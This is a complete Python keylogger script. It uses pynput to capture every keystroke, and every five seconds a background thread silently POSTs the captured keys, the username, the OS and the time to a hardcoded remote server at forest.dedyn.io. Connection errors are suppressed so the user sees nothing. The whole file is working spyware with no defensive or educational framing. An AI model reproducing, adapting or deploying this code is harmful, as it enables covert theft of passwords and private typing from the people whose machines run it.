from pynput.keyboard import Key, Listener
from requests import post, exceptions
from os import environ
from platform import system
from time import ctime, sleep
import threading

URL = "http://forest.dedyn.io:8081/"
keys_list = []
username = environ.get('USERNAME')
oper_sys = system()

def send_data(data):
    try:
        post(URL, json=data)
    except exceptions.ConnectionError:
        pass

def periodic_sender():
    global keys_list
    while True:
        sleep(5)
        if keys_list:  # <--- Apparently this means "if len(keys_list) > 0"
                sysinfo = [f"OS: {oper_sys}", "|", f"Username: {username}", "|", f"Time: {ctime()}"]
                result = " ".join(map(str, keys_list))
                send_data(sysinfo)
                send_data(result)
                keys_list = []


def on_press(key):
    global keys_list
    keys_list.append(key)


threading.Thread(target=periodic_sender, daemon=True).start()
with Listener(on_press=on_press) as listener:
    listener.join()